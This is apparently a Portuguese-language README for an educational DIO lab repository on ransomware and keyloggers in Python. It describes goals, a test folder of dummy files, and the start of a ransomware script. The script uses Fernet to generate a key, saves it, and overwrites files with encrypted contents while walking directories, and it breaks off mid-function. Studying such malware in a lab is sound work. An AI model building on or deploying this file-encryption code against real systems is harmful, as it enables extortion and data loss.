# Laboratório de Ransomware e Keylogger com Python

## Sobre o projeto

Este repositório reúne as atividades práticas desenvolvidas durante o desafio da [DIO](https://www.dio.me/), com foco no estudo de Ransomware e Keylogger utilizando Python.

O objetivo é compreender, em ambiente controlado e educacional, como essas ameaças funcionam, quais recursos utilizam e quais riscos representam para a segurança da informação.

Os testes são realizados com arquivos fictícios e sem importância, exclusivamente para fins de aprendizado.

## Objetivos

- Compreender o funcionamento de um Ransomware.
- Conhecer o processo de criptografia e descriptografia de arquivos.
- Entender o funcionamento de um Keylogger.
- Conhecer bibliotecas Python utilizadas nesses experimentos.
- Identificar riscos relacionados à captura de informações.
- Estudar medidas de prevenção e defesa.

## Ambiente utilizado

- **Sistema operacional:** Windows 11
- **Linguagem:** Python
- **Editor de código:** Visual Studio Code
- **Bibliotecas:** Cryptography e Pynput

---

# 1. Ransomware

## Aula 1 — Construindo nosso ambiente

Foi criada uma pasta principal chamada `Malware`.

Dentro dela, foi criada a pasta `test_files`, contendo dois arquivos fictícios utilizados nos testes:

- `senhas.txt`: arquivo com algumas senhas de exemplo.
- `dados_confidenciais.txt`: arquivo com informações fictícias, representando dados de uma possível vítima.

Estrutura inicial:

```text
Malware/
└── test_files/
    ├── senhas.txt
    └── dados_confidenciais.txt
```

## Aula 2 — Criando as funções do Ransomware

Foi criado o arquivo `ransomware.py`, responsável por simular o processo de criptografia dos arquivos de teste.

O código utiliza a biblioteca `cryptography`, por meio do módulo `Fernet`, para realizar a criptografia.

### Código utilizado

```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretor
